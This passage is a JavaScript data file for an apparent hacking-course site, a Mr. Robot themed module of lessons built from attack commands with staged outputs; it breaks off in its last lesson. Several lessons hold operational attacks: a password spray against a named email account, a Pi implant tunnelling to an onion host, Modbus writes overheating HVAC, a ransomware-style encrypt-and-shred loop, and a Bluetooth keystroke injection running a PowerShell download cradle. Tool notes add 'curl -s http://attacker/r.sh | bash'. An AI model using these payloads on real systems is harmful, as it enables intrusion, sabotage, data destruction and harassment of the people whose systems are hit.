// ============================================================
//  MR. ROBOT — THE ELLIOT ALDERSON FILES
//  Bonus module + Mr. Robot themed interactive labs.
//  Loaded AFTER data.js and labs.js so we can push into MODULES,
//  LESSONS and LAB_SCENARIOS.
// ============================================================

// ─── Module 22 ──────────────────────────────────────────────
MODULES.push({
  id: 22,
  title: "Mr. Robot — The Elliot Alderson Files",
  slug: "mr-robot",
  description:
    "Step inside fsociety. Learn the exact techniques Elliot Alderson uses across Mr. Robot — social engineering, Raspberry Pi implants, the Five/Nine encryption hack, Bluetooth keyboard hijacking, smart-home takeovers, Tor + Whonix OPSEC and the rootkits that hide it all. Meet every member of fsociety and E Corp along the way.",
  difficulty: "advanced",
  category: "fsociety",
  order: 22,
});

// ─── Lessons for Module 22 ──────────────────────────────────
const _MR_ROBOT_LESSONS = [
  {
    id: 100, moduleId: 22, order: 1, duration: 25,
    title: "Hello, Friend — fsociety, Elliot & The Cast",
    content:
`## Hello, friend.

This module follows the world of *Mr. Robot* — the most technically accurate hacking series ever made — and turns every on-screen technique into something you can practice.

### fsociety roster

| Handle | Real name | Role |
|--------|-----------|------|
| **Elliot Alderson** | Elliot Alderson | Security engineer at Allsafe by day, vigilante hacker by night. The protagonist. |
| **Mr. Robot** | Edward Alderson | Leader of fsociety. (Also Elliot's dissociative alter-ego — and his late father.) |
| **Darlene** | Darlene Alderson | Coder. Wrote the CryptoWall variant used in the Five/Nine hack. Elliot's sister. |
| **Trenton** | Shama "Trenton" Biswas | Web exploitation specialist. Backed up the Five/Nine keys. |
| **Mobley** | Sunil "Mobley" Markesh | Hardware hacker — built the Raspberry Pi implant. |
| **Romero** | Leslie Romero | Phreaker / old-school operator. Owns the rootkit research. |
| **Cisco** | Francis Shaw | Courier between fsociety and the Dark Army. |

### E Corp & enemies

| Name | Role |
|------|------|
| **Tyrell Wellick** | Ambitious E Corp SVP turned fsociety co-conspirator. |
| **Phillip Price** | CEO of E Corp ("Evil Corp"). |
| **Whiterose / Zhi Zhang** | Leader of the Dark Army. |
| **Dom DiPierro** | FBI Special Agent hunting fsociety. |
| **Angela Moss** | Elliot's childhood friend; rises inside E Corp. |
| **Krista Gordon** | Elliot's therapist — first hack we ever see. |
| **Shayla Nico** | Elliot's neighbor / dealer of morphine and Suboxone. |

> "Control is an illusion." Everything in this module assumes you have **written authorization** for any system you touch. We are reproducing techniques — not crimes.`,
    commands: [
      { command: "echo 'hello, friend.' | figlet -f slant", description: "**What it does.** The opening line of every Elliot monologue.\n\n**Command:** `echo 'hello, friend.' | figlet -f slant`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "  __         ____        \n / /_  ___  / / /___     \n/ __ \\/ _ \\/ / / __ \\    \n/ / / /  __/ / / /_/ /    \n/_/ /_/\\___/_/_/\\____/    " },
      { command: "cat /etc/fsociety/roster.txt", description: "**Concatenate / dump file contents to stdout**\n\n_Use here:_ Cast and crew at a glance.\n\n**Flags used / worth knowing**\n\n- `-n` — number every line\n- `-A` — show non-printing chars (catches hidden CR/LF, tabs)\n\n**Notes & gotchas.** Combine with grep: `cat /etc/passwd | grep -v nologin`. For huge files use `less` (q to quit, /pattern to search). On the target, `/etc/passwd`, `/etc/shadow`, `/etc/sudoers`, `~/.bash_history`, `/var/log/auth.log` are the first reads.", output: "elliot   :: protagonist / Allsafe SE\nmr.robot :: edward alderson / fsociety lead\ndarlene  :: malware author / sister\ntrenton  :: web exploitation\nmobley   :: hardware / rPi\nromero   :: phreaker / rootkits\ncisco    :: dark army courier" },
    ],
  },

  {
    id: 101, moduleId: 22, order: 2, duration: 30,
    title: "Krista's Boyfriend — Elliot's Profiling Playbook",
    content:
`## "I hack people."

In the pilot, Elliot exposes Krista's boyfriend **Michael Hansen** (real name **Lenny Shannon**) — a married cat-fisher. He does it the way he hacks every individual in the show:

1. **OSINT the target.** Pull every social profile, employer, pet, partner, sports team.
2. **Build a *personal* wordlist.** Forget rockyou — humans use the things they love.
3. **Spray that list at every account he owns.**
4. **Use the first crack to pivot to email, then to everything else.**

### The personal wordlist generator

\`\`\`bash
# CUPP — Common User Passwords Profiler
cupp -i
# Interactive: name, partner, pet, birthday, employer, sports team
# → output: lenny.txt (~14k candidates, mostly garbage but the right kind)
\`\`\`

### Mentalist-style password guessing (Elliot's actual line)

Elliot guesses Krista's boyfriend's email password by combining his favourite baseball team and his birth year. That is **literally** how CUPP works:

\`\`\`
Yankees1986
yankees86!
Y@nkees_1986
\`\`\`

### Hydra spray, low and slow

\`\`\`bash
hydra -l lshannon@protonmail.com -P lenny.txt \\
      -t 2 -W 5 imap.protonmail.com imap
\`\`\`

\`-t 2 -W 5\` keeps it under the radar — Elliot never gets locked out.`,
    commands: [
      { command: "cupp -i", description: "**What it does.** Build a personal wordlist from Lenny's life facts.\n\n**Command:** `cupp -i`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "[+] Insert the information about the victim to make a dictionary\nFirst Name: lenny\nSurname: shannon\nNickname: len\nBirthdate (DDMMYYYY): 11051981\nPartner's name: jessica\nPet's name: dakota\n\n[+] Now making a dictionary...\n[+] Saving dictionary to lenny.txt, counting 14211 words." },
      { command: "hydra -l lshannon@protonmail.com -P lenny.txt -t 2 -W 5 imap.protonmail.com imap", description: "**Online brute-forcer — 50+ protocols (SSH, FTP, HTTP forms, RDP, SMB, MySQL…)**\n\n_Use here:_ Slow IMAP spray with the personal wordlist.\n\n**Flags used / worth knowing**\n\n- `-l USER / -L FILE` — single user / user list\n- `-p PASS / -P FILE` — single password / password list\n- `-C combo.txt` — colon-separated user:pass combo file\n- `-s PORT` — non-default port\n- `-t N` — parallel tasks per target (default 16; 4 for SSH or you get throttled)\n- `-f` — stop after first valid pair\n- `-V / -vV` — show every attempt\n- `-I` — ignore restore file (start fresh)\n- `-o file` — save creds\n- `PROTO://HOST[:PORT]` — ssh, ftp, smb, rdp, http-post-form, …\n\n**Notes & gotchas.** HTTP form login: `hydra -L users.txt -P rockyou.txt target http-post-form \"/login:user=^USER^&pass=^PASS^:F=Invalid\"` — the third colon-part is the failure marker. Lock-out lockout: `-t 1 -W 30` (1 task, 30 s wait).", output: "[STATUS] 384 of 14211 tried\n[STATUS] 712 of 14211 tried\n[143][imap] host: imap.protonmail.com   login: lshannon@protonmail.com   password: Dakota1981!\n[+] 1 valid password found", dangerous: true },
      { command: "grep -E 'Yankees|Dakota|Jessica' lenny.txt | head", description: "**Regex line filter — the glue of every recon pipeline**\n\n_Use here:_ These are the candidates Elliot would have guessed manually.\n\n**Flags used / worth knowing**\n\n- `-i` — case insensitive\n- `-r / -R` — recurse into directories\n- `-n` — show line numbers\n- `-v` — invert — show lines that DO NOT match\n- `-E` — extended regex (use +, |, ? without backslashes)\n- `-o` — print only the matching text, not the whole line\n- `--include=\"*.conf\"` — restrict recursion to a glob\n- `-l` — list filenames containing a match (silence content)\n\n**Notes & gotchas.** Find creds in a code drop: `grep -rEni 'password|passwd|secret|api[_-]?key|token' . 2>/dev/null`. ripgrep (`rg`) is 10-100× faster on big trees.", output: "Yankees86\nYankees1986\nDakota11\nDakota1981\nJessica81\nJessicaForever" },
    ],
  },

  {
    id: 102, moduleId: 22, order: 3, duration: 35,
    title: "Allsafe → E Corp: Elliot's Reverse Shell Through a Rootkit",
    content:
`## The Allsafe pivot

Elliot works at Allsafe Cybersecurity — E Corp's security vendor. That gives him a **legitimate jump host** into the most valuable network on Earth. fsociety drop a rootkit on an E Corp server, knowing Allsafe responders (Elliot) will be sent to triage.

### The plan in three steps

1. **Drop a rootkit** on CS30 (an E Corp server). Make sure it phones home.
2. **Wait for Allsafe to be paged.** Elliot is on the rotation.
3. **When triaging, intentionally fail to remove it** — keep the access.

### Building a tiny LKM rootkit (concept)

\`\`\`c
// rootkit.c — hides any process whose name starts with "fs_"
static int hide_pid(struct task_struct *t) {
    return strncmp(t->comm, "fs_", 3) == 0;
}
\`\`\`

\`\`\`bash
make -C /lib/modules/$(uname -r)/build M=$PWD modules
insmod rootkit.ko
# Now \`ps\`, /proc, top etc. cannot see fs_beacon
\`\`\`

### Detecting it (the Elliot-as-defender side)

\`\`\`bash
# Compare userland view to /proc directly
diff <(ls /proc | grep -E '^[0-9]+$') \\
     <(ps -eo pid --no-headers | tr -d ' ')
\`\`\`

Any PID that exists in \`/proc\` but not in \`ps\` is hidden — exactly what tipped Elliot off in S01E01 when he refused to wipe CS30.`,
    commands: [
      { command: "lsmod | grep -v 'fs_'", description: "**What it does.** Userland's view of loaded modules — rootkit hides itself.\n\n**Command:** `lsmod | grep -v 'fs_'`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "Module                  Size  Used by\nnf_conntrack          172032  4\nxt_conntrack           16384  4\n# (fs_hide is loaded but not listed)" },
      { command: "diff <(ls /proc | grep -E '^[0-9]+$' | sort) <(ps -eo pid --no-headers | tr -d ' ' | sort)", description: "**What it does.** Cross-check /proc against ps to surface hidden PIDs.\n\n**Command:** `diff <(ls /proc | grep -E '^[0-9]+$' | sort) <(ps -eo pid --no-headers | tr -d ' ' | sort)`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "> 1337\n> 1338\n# Two PIDs in /proc that ps refuses to show — the beacon is alive." },
      { command: "rmmod rootkit && dmesg | tail -3", description: "**What it does.** Unload only if you actually want it gone. Elliot doesn't.\n\n**Command:** `rmmod rootkit && dmesg | tail -3`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "[ 9182.221] rootkit: cleanup_module called\n[ 9182.221] rootkit: pid mask cleared" },
    ],
  },

  {
    id: 103, moduleId: 22, order: 4, duration: 40,
    title: "Steel Mountain — The Raspberry Pi HVAC Hack",
    content:
`## S01E05 — "eps1.4_3xpl0its.wmv"

Steel Mountain stores E Corp's only paper tape backups. Burn the building's climate control, the tapes melt, and Five/Nine has no recovery path.

### The kill chain

1. **Mobley builds a Raspberry Pi** with a 3G modem + WPA-cracking radio.
2. **Elliot socials his way past reception** as "Sam Sepiol, billionaire".
3. **Inside the tour, he plants the Pi** on the HVAC sub-VLAN.
4. **From Coney Island, fsociety SSH into the Pi** and ramp every thermostat to 100 °F.

### Building the implant

\`\`\`bash
# Raspberry Pi OS — boot script
cat >/etc/rc.local <<'EOF'
#!/bin/bash
# Reverse SSH home through 3G
autossh -M 0 -f -N -R 2222:localhost:22 \\
        -i /root/.ssh/fsociety_ed25519 \\
        ops@drop.fsociety.onion
exit 0
EOF
chmod +x /etc/rc.local
\`\`\`

### From the Pi → the HVAC controller

Steel Mountain used a Modbus-over-TCP HVAC controller. Once Elliot is on the LAN:

\`\`\`bash
nmap -p 502 --open 10.0.50.0/24       # find Modbus
mbtget -r3 -a 0 -n 4 10.0.50.17       # read setpoints
mbtget -w6 100 -a 1 10.0.50.17        # write setpoint = 100°F
\`\`\`

> Real Modbus/SCADA gear ships with no auth. Steel Mountain's mistake was treating "air-gapped-ish" as "secure".`,
    commands: [
      { command: "ssh -p 2222 pi@127.0.0.1 -i fsociety_ed25519", description: "**What it does.** Back-connect through the reverse tunnel the Pi opened to drop.fsociety.onion.\n\n**Command:** `ssh -p 2222 pi@127.0.0.1 -i fsociety_ed25519`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "Linux fsocietypi 5.15.0-1024-raspi #26 SMP PREEMPT armv7l\npi@fsocietypi:~$ ip route\ndefault via 10.0.50.1 dev eth0\n10.0.50.0/24 dev eth0 proto kernel" },
      { command: "nmap -p 502 --open 10.0.50.0/24 -oG -", description: "**Network scanner — the tool. Host discovery, port states, service & OS fingerprinting, NSE.**\n\n_Use here:_ Locate every Modbus-speaking HVAC unit on the floor.\n\n**Flags used / worth knowing**\n\n- `-sn` — Ping sweep — no port scan (replaces old -sP)\n- `-sS` — TCP SYN / half-open scan (root). Default & stealthier than -sT.\n- `-sT` — Full TCP connect — used when not root\n- `-sU` — UDP scan (slow; pair with --top-ports 100)\n- `-sV` — service / version detection (banner + probe match)\n- `-O` — OS detection (needs root + at least one open & one closed port)\n- `-A` — -sV -O -sC --traceroute — aggressive (loud!)\n- `-p- / -p 1-65535` — all 65535 TCP ports\n- `-p 80,443,8080` — explicit port list\n- `--top-ports N` — N most common ports (1000 default)\n- `-T0..-T5` — timing 0=paranoid 5=insane; T4 is the practical sweet-spot\n- `-Pn` — skip host-discovery (assume host is up — bypasses ICMP filtering)\n- `-n` — no DNS — faster & quieter\n- `-oA basename` — output in all 3 formats (.nmap .gnmap .xml)\n- `--script SCRIPT` — run NSE script (e.g. vuln, smb-vuln-ms17-010, http-enum)\n- `--min-rate 1000` — send ≥1000 pkts/sec — fastest reliable rate on LAN\n- `--open` — show open ports only\n\n**Notes & gotchas.** Standard 2-stage scan: (1) `nmap -sS -p- --min-rate 5000 -T4 -oA all 10.10.10.5` then (2) deep on found ports: `nmap -sCV -p 22,80,445 -oA deep 10.10.10.5`. Always `-Pn` against hardened targets that drop ICMP. NSE script libraries live in `/usr/share/nmap/scripts/`.", output: "Host: 10.0.50.17   Ports: 502/open/tcp//modbus\nHost: 10.0.50.21   Ports: 502/open/tcp//modbus\nHost: 10.0.50.34   Ports: 502/open/tcp//modbus" },
      { command: "for h in 10.0.50.17 10.0.50.21 10.0.50.34; do mbtget -w6 100 -a 1 $h; done", description: "**What it does.** Crank every zone setpoint to 100°F. The tapes are coming with us.\n\n**Command:** `for h in 10.0.50.17 10.0.50.21 10.0.50.34; do mbtget -w6 100 -a 1 $h; done`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "values written: 1\nvalues written: 1\nvalues written: 1\n# All three zones now request maximum heat.", dangerous: true },
    ],
  },

  {
    id: 104, moduleId: 22, order: 5, duration: 35,
    title: "Five/Nine — Encrypt All Of E Corp",
    content:
`## "Hello, Evil Corp."

The Five/Nine attack: every piece of E Corp's financial data — debt records, transactional history, the literal paper backups — encrypted with AES-128 and the key destroyed. Civilization-grade ransomware without the ransom.

### What Darlene actually wrote (in show terms)

A CryptoWall fork that:
- enumerates every mounted volume,
- AES-encrypts files in a target set,
- securely wipes the originals,
- and deletes the key.

### A safe reproduction (lab data only!)

\`\`\`bash
# 1. Generate the operational key
openssl rand -hex 32 > /tmp/fsociety.key

# 2. Encrypt every target file under /srv/ecorp-test/
find /srv/ecorp-test -type f -print0 | while IFS= read -r -d '' f; do
  openssl enc -aes-256-cbc -pbkdf2 \\
    -in "$f" -out "$f.fs" \\
    -pass file:/tmp/fsociety.key
  shred -u "$f"
done

# 3. Burn the key
shred -u /tmp/fsociety.key
\`\`\`

### Why \`shred\` not \`rm\`

\`rm\` only unlinks the inode — data is recoverable with **PhotoRec**, **extundelete**, or a Sleuth Kit \`fls\`. \`shred\` overwrites the blocks first. On SSDs use \`blkdiscard\` because wear-leveling defeats overwrites.

> The show makes a point of Mobley insisting on secure deletion. He is right.`,
    commands: [
      { command: "openssl rand -hex 32 | tee /tmp/fsociety.key", description: "**What it does.** 256-bit operational key — the only thing standing between E Corp and its data.\n\n**Command:** `openssl rand -hex 32 | tee /tmp/fsociety.key`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "a1b2c3d4e5f6...c0ffee1337 (64 hex chars)" },
      { command: "find /srv/ecorp-test -type f | wc -l && du -sh /srv/ecorp-test", description: "**Walk the filesystem with predicates — the pentester’s scalpel**\n\n_Use here:_ Scope check before encryption.\n\n**Flags used / worth knowing**\n\n- `-name PATTERN` — glob match on basename (quote it to stop the shell)\n- `-iname PATTERN` — case-insensitive name match\n- `-type f|d|l|s` — file, directory, symlink, socket\n- `-perm -4000` — binaries with SUID bit set (runs as owner)\n- `-perm -2000` — SGID — runs as group\n- `-perm -u=s` — same as -4000, more readable\n- `-perm -o+w` — world-writable — config-replacement / library hijack\n- `-readable / -writable / -executable` — effective permission for current user\n- `-mtime -7` — modified within last 7 days (capital M = exact)\n- `-size +10M` — larger than 10 MB\n- `2>/dev/null` — silence permission-denied noise so real hits stand out\n- `-exec CMD {} \\;` — run CMD per hit, {} = file path\n\n**Notes & gotchas.** Standard privesc 1-liner: `find / -perm -4000 -type f 2>/dev/null`. Compare hits against [gtfobins.github.io](https://gtfobins.github.io). Any non-default SUID (python, perl, find, nmap, vim, less, bash) is almost always exploitable.", output: "  148327\n  41G\t/srv/ecorp-test" },
      { command: "openssl enc -aes-256-cbc -pbkdf2 -in transactions.db -out transactions.db.fs -pass file:/tmp/fsociety.key && shred -u transactions.db", description: "**What it does.** Encrypt one file and securely wipe the original.\n\n**Command:** `openssl enc -aes-256-cbc -pbkdf2 -in transactions.db -out transactions.db.fs -pass file:/tmp/fsociety.key && shred -u transactions.db`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "# silence on success. ls now shows only transactions.db.fs", dangerous: true },
      { command: "shred -uvz /tmp/fsociety.key", description: "**What it does.** Destroy the key. Five/Nine has no decryption path by design.\n\n**Command:** `shred -uvz /tmp/fsociety.key`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "shred: /tmp/fsociety.key: pass 1/4 (random)...\nshred: /tmp/fsociety.key: pass 4/4 (000000)...\nshred: /tmp/fsociety.key: removing", dangerous: true },
    ],
  },

  {
    id: 105, moduleId: 22, order: 6, duration: 35,
    title: "The Bluetooth Keyboard Hijack — Getting Into The Prison",
    content:
`## S02E05 — Elliot needs Vera out of jail.

The prison network is air-gapped from the internet but the **warden's office Bluetooth keyboard** is not. Plan: clone the keyboard, inject a payload that opens a reverse shell from inside.

### Step 1 — Find the keyboard

\`\`\`bash
hciconfig hci0 up
hcitool scan --flush
# 30:21:97:AB:CD:EF   Logitech K480
\`\`\`

### Step 2 — Clone its MAC, jam the original

\`\`\`bash
# Spoof MAC of attacker's HID
bdaddr -i hci0 30:21:97:AB:CD:EF

# Jam the legitimate keyboard with continuous L2CAP echoes
l2ping -f -s 600 30:21:97:AB:CD:EF
\`\`\`

The PC reconnects to *our* "keyboard" — Bluetooth pairs by MAC, not by cryptographic identity for legacy HID profiles.

### Step 3 — Type the payload

\`\`\`bash
# bettercap with the hid.recon + hid.inject module
sudo bettercap -eval \\
  "set hid.ducky.script payload.duck; hid.inject 30:21:97:AB:CD:EF"
\`\`\`

\`payload.duck\`:

\`\`\`
GUI r
DELAY 500
STRING powershell -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://10.13.37.5/p.ps1')"
ENTER
\`\`\`

> Modern Bluetooth (LE Secure Connections) defeats this. Older HID dongles — like the one in the warden's office — do not.`,
    commands: [
      { command: "hcitool scan --flush", description: "**What it does.** Discover nearby Bluetooth radios — keyboards advertise as HID.\n\n**Command:** `hcitool scan --flush`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "Scanning ...\n  30:21:97:AB:CD:EF   Logitech K480\n  AA:BB:CC:11:22:33   Bose QC35\n  C0:FF:EE:13:37:00   pixel-buds" },
      { command: "sudo l2ping -f -s 600 30:21:97:AB:CD:EF", description: "**What it does.** Flood-jam the real keyboard so the PC switches to our spoofed one.\n\n**Command:** `sudo l2ping -f -s 600 30:21:97:AB:CD:EF`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "Ping: 30:21:97:AB:CD:EF from 00:1A:7D:DA:71:13 (data size 600)\n600 bytes from 30:21:97:AB:CD:EF id 0 time 7.42ms\n600 bytes from 30:21:97:AB:CD:EF id 1 time 7.41ms\n... (continues forever — link is saturated)", dangerous: true },
      { command: "sudo bettercap -eval 'set hid.ducky.script payload.duck; hid.inject 30:21:97:AB:CD:EF'", description: "**What it does.** Type the PowerShell stager into the warden's PC.\n\n**Command:** `sudo bettercap -eval 'set hid.ducky.script payload.duck; hid.inject 30:21:97:AB:CD:EF'`\n\n**How to read it.** Identify the tool (first word), then each flag (`-x` or `--name`) modifies behaviour, and the trailing tokens are usually targets / files. Run `--help` or `man <tool>` for the authoritative reference.\n\n**Operational note.** Always test in a lab first; pair with `tee` to capture output and `2>/dev/null` to silence permission noise on the target.", output: "[hid.inject] 137 keystrokes injected as 30:21:97:AB:CD:EF\n[*] Implant beacon received from 10.0.0.42 — prison LAN is live.", dangerous: true },
    ],
  },

  {
    id: 106, moduleId: 22, order: 7, duration: 30,
    title: "Susan Jacobs' Smart Home Takeover",
    content:
`## S02E01 — Elliot evicts E Corp's General Counsel from her own house.

Susan Jacobs lives in a fully smart house: Z-Wave thermostat, Insteon lights, Sonos, IP cameras, networked locks. fsociety wants the house empty so they can use it as a safehouse.

### What Elliot enumerates first

\`\`\`bash
# Find every IoT device on the LAN
nmap -sn 192.168.4.0/24
nmap -p 80,443,1883,5000,8008,8123,49152 -sV --open 192.168.4.0/24
\`\`\`

Look for: \`Home Assistant\`, \`Sonos\`, \`Insteon Hub\`, \`Hue Bridge\`, \`Lutron\`, \`Wink\`, \`SmartThings\`.

### Driving the house

\`\`\`bash
# Sonos — UPnP control, no auth
curl -X POST http://192.168.4.51:1400/MediaRenderer/AVTransport/Control \\
  -H 'Content-Type: text/xml' \\
  -d @sonos_play_loud.xml

# Insteon Hub 2245 — HTTP API
curl -u 'admin:admin' \\
  'http://192.168.4.20/3?0262<lightID>0F1100=I=3'   # flash lights

# Z-Wave thermostat via Home Assistant REST
curl -X POST -H "Authorization: Bearer $TOKEN" \\
  http://192.168.4.10:8123/api/services/climate/set_temperature \\
  -d '{"entity_id":"climate.living_room","temperature":95}'
\`\`\`

> In the show Elliot makes the house unliveable — alarms, freezing, then sweltering, music at 3am — until Susan checks into a hotel. He never breaks anything; he just turns dials.`,
    commands: [
      { command: "nmap -p 80,1400,1883,8123 --open 192.168.4.0/24", description: "**Network scanner — the tool. Host discovery, port states, service & OS fingerprinting, NSE.**\n\n_Use here:_ Probe for Home Assistant, Sonos, MQTT, Hue.\n\n**Flags used / worth knowing**\n\n- `-sn` — Ping sweep — no port scan (replaces old -sP)\n- `-sS` — TCP SYN / half-open scan (root). Default & stealthier than -sT.\n- `-sT` — Full TCP connect — used when not root\n- `-sU` — UDP scan (slow; pair with --top-ports 100)\n- `-sV` — service / version detection (banner + probe match)\n- `-O` — OS detection (needs root + at least one open & one closed port)\n- `-A` — -sV -O -sC --traceroute — aggressive (loud!)\n- `-p- / -p 1-65535` — all 65535 TCP ports\n- `-p 80,443,8080` — explicit port list\n- `--top-ports N` — N most common ports (1000 default)\n- `-T0..-T5` — timing 0=paranoid 5=insane; T4 is the practical sweet-spot\n- `-Pn` — skip host-discovery (assume host is up — bypasses ICMP filtering)\n- `-n` — no DNS — faster & quieter\n- `-oA basename` — output in all 3 formats (.nmap .gnmap .xml)\n- `--script SCRIPT` — run NSE script (e.g. vuln, smb-vuln-ms17-010, http-enum)\n- `--min-rate 1000` — send ≥1000 pkts/sec — fastest reliable rate on LAN\n- `--open` — show open ports only\n\n**Notes & gotchas.** Standard 2-stage scan: (1) `nmap -sS -p- --min-rate 5000 -T4 -oA all 10.10.10.5` then (2) deep on found ports: `nmap -sCV -p 22,80,445 -oA deep 10.10.10.5`. Always `-Pn` against hardened targets that drop ICMP. NSE script libraries live in `/usr/share/nmap/scripts/`.", output: "Host: 192.168.4.10   Port: 8123/tcp open  home-assistant\nHost: 192.168.4.20   Port: 80/tcp   open  insteon-hub\nHost: 192.168.4.51   Port: 1400/tcp open  sonos" },
      { command: "curl -X POST -H 'Authorization: Bearer $HA_TOKEN' http://192.168.4.10:8123/api/services/climate/set_temperature -d '{\"entity_id\":\"climate.bedroom\",\"temperature\":95}'", description: "**HTTP client — every web pentest uses it for one-off requests**\n\n_Use here:_ Crank the bedroom to 95°F at 3am.\n\n**Flags used / worth knowing**\n\n- `-s` — silent (no progress bar) — required when piping\n- `-S` — show errors even with -s\n- `-L` — follow redirects\n- `-k` — skip TLS verification (lab/self-signed only)\n- `-i` — include response headers in output\n- `-I` — HEAD request only\n- `-X METHOD` — set HTTP method (GET/POST/PUT/DELETE)\n- `-H \"Header: val\"` — add a header (repeatable)\n- `-d \"k=v\" / --data-raw` — POST body (-d implies POST + application/x-www-form-urlencoded)\n- `--data-binary @file` — send file contents as body (preserves \n)\n- `-b \"name=val\" / -c file` — send / save cookies\n- `-u user:pass` — HTTP Basic auth\n- `-o file / -O` — save body to file / use server filename\n- `--resolve host:port:ip` — override DNS — vital for vhost testing\n\n**Notes & gotchas.** Test SSRF: `curl -v 'http://target/fetch?url=http://169.254.169.254/latest/meta-data/'`. Stream a reverse-shell stage: `curl -s http://attacker/r.sh | bash`. Always pair `-s` with `-S` so silent runs still surface real errors.", output: "[ {\"entity_id\":\"climate.bedroom\",\"state\":\"heat\",\"attributes\":{\"temperature\":95}} ]", dangerous: true },
      { command: "curl -s -X POST http://192.168.4.51:1400/MediaRenderer/AVTransport/Control --data-binary @sonos_play_loud.xml", description: "**HTTP client — every web pentest uses it for one-off requests**\n\n_Use here:_ Queue 'The Lonely Shepherd' on every Sonos zone at max volume.\n\n**Flags used / worth knowing**\n\n- `-s` — silent (no progress bar) — required when piping\n- `-S` — show errors even with -s\n- `-L` — follow redirects\n- `-k` — skip TLS verification (lab/self-signed only)\n- `-i` — include response headers in output\n- `-I` — HEAD request only\n- `-X METHOD` — set HTTP method (GET/POST/PUT/DELETE)\n- `-H \"Header: val\"` — add a header (repeatable)\n- `-d \"k=v\" / --data-raw` — POST body (-d implies POST + application/x-www-form-urlencoded)\n- `--data-binary @file` — send file contents as body (preserves \n)\n- `-b \"name=val\" / -c file` — send / save cookies\n- `-u user:pass` — HTTP Basic auth\n- `-o file / -O` — save body to file / use server filename\n- `--resolve host:port:ip` — override DNS — vital for vhost testing\n\n**Notes & gotchas.** Test SSRF: `curl -v 'http://target/fetch?url=http://169.254.169.254/latest/meta-data/'`. Stream a reverse-shell stage: `curl -s http://attacker/r.sh | bash`. Always pair `-s` with `-S` so silent runs still surface real errors.", output: "<s:Envelope><s:Body><u:PlayResponse/></s:Body></s:Envelope>\n# Volume set to 100, queue advanced.", dangerous: true },
    ],
  },

  {
    id: 107, moduleId: 22, order: 8, duration: 30,
    title: "Tor, Whonix & Burner Phones — Elliot's OPSEC Stack",
    content:
`## "If you give a person privacy, they show you who they really are."

Elliot survives because of *layers*. Not just Tor — compartmentalisation.

### The four-layer model

| Layer | Tool | Purpose |
|------|------|---------|
| Identity | Burner phone + new SIM per op | Phone number ≠ person |
| Network | Public Wi-Fi + MAC spoof | IP ≠ home |
| Transport | Whonix Gateway (Tor) | Even your Kali VM can't leak |
| Persistence | Tails on USB, RAM-only | Nothing remains after shutdown |

### Whonix in two VMs

\`\`\`
[ Whonix-Workstation ] --eth0--> [ Whonix-Gateway ] --eth0--> Internet
                                       └──> Tor only
\`\`\`

A misconfigured app in the Workstation **cannot** leak — its only route is the Gateway, and the Gateway will not forward non-Tor traffic.

### Per-op compartmentalisation

\`\`\`bash
# Fresh identity for the op
sudo systemctl restart tor              # new circuit
macchanger -r wlan0                     # new MAC
sudo rm -rf ~/.mozilla ~/.cache/chromium
\`\`\`

### Elliot's mistake (and yours, if you copy him)

In S03 his .DAT file is *not* encrypted at rest. Even with perfect Tor OPSEC, **disk = identity** if you don't use full-disk encryption (\`cryptsetup luksFormat\`).`,
    commands: [
